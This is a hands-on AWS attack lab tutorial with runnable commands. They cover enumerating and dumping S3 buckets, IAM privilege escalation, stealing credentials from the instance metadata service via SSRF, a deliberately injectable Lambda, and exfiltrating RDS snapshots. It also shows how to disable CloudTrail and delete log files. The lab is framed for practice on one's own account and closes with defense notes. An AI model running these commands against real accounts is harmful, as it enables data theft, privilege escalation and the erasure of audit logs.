# Cloud Hacking (AWS) — Lab

## Overview

Cloud misconfigurations are the #1 source of data breaches. S3 buckets leaking data, IAM roles that escalate privileges, metadata services that spill secrets. All labs against your **own AWS account** (use a throwaway account).

---

## 1. Set Up a Vulnerable AWS Account

Use `cloudgoat` or `flaws.cloud` for practice:

```bash
# CloudGoat — purposely vulnerable AWS scenarios
git clone https://github.com/RhinoSecurityLabs/cloudgoat.git
cd cloudgoat
pip install -r requirements.txt

# Configure AWS credentials
aws configure

# Deploy a vulnerable scenario
python cloudgoat.py create iam_privesc_by_attachment
python cloudgoat.py create ec2_ssrf
```

---

## 2. S3 Bucket Enumeration

S3 buckets are the most common data leak source.

### Manual enumeration

```bash
# Common bucket naming patterns
for name in target target-backup target-dev target-logs target-data; do
    aws s3 ls s3://$name --no-sign-request 2>/dev/null && echo "OPEN: $name"
    aws s3 ls s3://$name 2>/dev/null && echo "AUTH: $name"
done
```

### Automated tools

```bash
# S3Scanner
git clone https://github.com/sa7mon/S3Scanner.git
cd S3Scanner
pip install -r requirements.txt
python s3scanner.py --bucket target --dump

# LazyS3
lazys3 target.com
```

### Check bucket policies

```bash
# If you find an open bucket
aws s3 ls s3://target-bucket --no-sign-request
aws s3 cp s3://target-bucket/secret.txt . --no-sign-request
aws s3 sync s3://target-bucket/ ./dump/ --no-sign-request
```

---

## 3. IAM Enumeration & Privilege Escalation

### Enumerate IAM

```bash
# List users
aws iam list-users
aws iam list-access-keys --user-name admin

# List roles
aws iam list-roles
aws iam list-attached-role-policies --role-name admin-role

# List policies
aws iam list-policies --scope Local
aws iam get-policy-version --policy-arn arn:aws:iam::ACCOUNT:policy/AdminPolicy --version-id v1
```

### Common IAM privilege escalation paths

```bash
# If you have iam:PassRole on an EC2 instance, launch with a higher-priv role
aws ec2 run-instances \
  --image-id ami-xxx \
  --instance-type t2.micro \
  --iam-instance-profile Name=higher-priv-role

# If you have iam:CreateAccessKey on another user
aws iam create-access-key --user-name admin
# Use the new keys to escalate

# If you have iam:UpdateAssumeRolePolicy on a role
# Modify trust policy to let your user assume it
```

### Pacu — AWS exploitation framework

```bash
git clone https://github.com/RhinoSecurityLabs/pacu.git
cd pacu
pip install -r requirements.txt
python pacu.py

# In Pacu console:
set_keys
run iam__enum_users_roles_policies
run iam__privesc_scan
run ec2__enum
run s3__enum
```

---

## 4. EC2 Metadata Service — SSRF to Credentials

If a web app has SSRF (Server-Side Request Forgery), hit the metadata endpoint:

```bash
# From within a vulnerable app
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
```

This returns AWS credentials for the instance's IAM role. Use them:

```bash
export AWS_ACCESS_KEY_ID=...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

aws s3 ls
aws ec2 describe-instances
```

### IMDSv2 bypass

If IMDSv2 is enabled (requires token), you might still bypass:

```bash
# If SSRF allows PUT requests (IMDSv1 from within instance)
TOKEN=$(curl -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
```

---

## 5. Lambda Injection

If an app uses user input unsanitized in Lambda functions:

```python
# Vulnerable Lambda (Python)
import os, boto3

def handler(event, context):
    user_input = event['queryStringParameters']['cmd']
    # This gives RCE in Lambda context
    os.system(user_input)
```

### From the Lambda context

```bash
# Inside Lambda (via RCE)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Get Lambda execution role credentials

# Exfiltrate env vars
env

# List Lambda functions in account
aws lambda list-functions --region us-east-1

# Invoke other functions
aws lambda invoke --function-name admin-function output.json
```

---

## 6. CloudTrail & Logging Evasion

### Disable CloudTrail (if you have permissions)

```bash
aws cloudtrail stop-logging --name trail-name
aws cloudtrail delete-trail --name trail-name
```

### Delete specific log entries

```bash
# Find the log entry for your action
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=CreateUser

# Delete the log file from S3
aws s3 rm s3://bucket-name/AWSLogs/ACCOUNT/CloudTrail/us-east-1/YYYY/MM/DD/xxx.json
```

---

## 7. RDS Enumeration

```bash
# List databases
aws rds describe-db-instances

# Check if publicly accessible
aws rds describe-db-instances --query "DBInstances[?PubliclyAccessible==\`true\`].[DBInstanceIdentifier,Endpoint.Address]"

# Snapshot sharing (exfiltrate via share)
aws rds modify-db-snapshot-attribute \
  --db-snapshot-identifier production-snapshot \
  --attribute-name restore \
  --values-to-add YOUR_AWS_ACCOUNT
```

---

## 8. Full Lab Script

```bash
#!/bin/bash
# AWS hacking lab — run against your own account

PROFILE=${1:-default}

echo "========================================="
echo "AWS Security Lab"
echo "Profile: $PROFILE"
echo "========================================="

# 1. IAM enumeration
echo ""
echo "[1] IAM Users:"
aws iam list-users --profile $PROFILE 2>/dev/null | jq -r '.Users[].UserName'

echo ""
echo "[2] IAM Roles:"
aws iam list-roles --profile $PROFILE 2>/dev/null | jq -r '.Roles[].RoleName'

echo ""
echo "[3] S3 buckets:"
aws s3 ls --profile $PROFILE 2>/dev/null

echo ""
echo "[4] Open S3 buckets (trying common names):"
for b in $(aws s3 ls --profile $PROFILE 2>/dev/null | awk '{print $3}'); do
    aws s3 ls s3://$b --no-sign-request 2>/dev/null && echo "  OPEN: $b"
done

echo ""
echo "[5] EC2 instances:"
aws ec2 describe-instances --profile $PROFILE 2>/dev/null | jq -r '.Reservations[].Instances[] | "\(.InstanceId) \(.State.Name) \(.PublicIpAddress // "N/A")"' 2>/dev/null

echo ""
echo "[6] Security groups with wide open ports:"
aws ec2 describe-security-groups --profile $PROFILE 2>/dev/null | jq '.SecurityGroups[] | select(.IpPermissions[].IpRanges[].CidrIp=="0.0.0.0/0") | .GroupName'

echo ""
echo "[7] RDS instances:"
aws rds describe-db-instances --profile $PROFILE 2>/dev/null | jq -r '.DBInstances[].DBInstanceIdentifier' 2>/dev/null

echo ""
echo "[+] Lab complete."
```

---

## 9. AWS Security Scanner — ScoutSuite

```bash
pip install scoutsuite
scout aws --profile default
# Opens a web report at http://localhost:8080
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `aws cli` | AWS API interaction |
| `Pacu` | AWS exploitation framework |
| `ScoutSuite` | Multi-cloud security audit |
| `CloudGoat` | Vulnerable AWS scenarios |
| `S3Scanner` | S3 bucket enumeration |
| `nimbostratus` | AWS privilege escalation |

---

## Defense Notes

- **Never use root access keys** — create per-service IAM users
- **Enable IMDSv2** — prevents SSRF credential theft
- **S3 block public access** — enabled by default at account level
- **S3 bucket policies** — restrict to specific IAM roles, never `Principal: "*"`
- **CloudTrail** — enabled in all regions, logs to immutable bucket
- **IAM Access Analyzer** — identifies resources shared with external entities
- **SCP (Service Control Policies)** — prevent root account actions
- After this lab: run ScoutSuite against your own account and see your misconfigurations
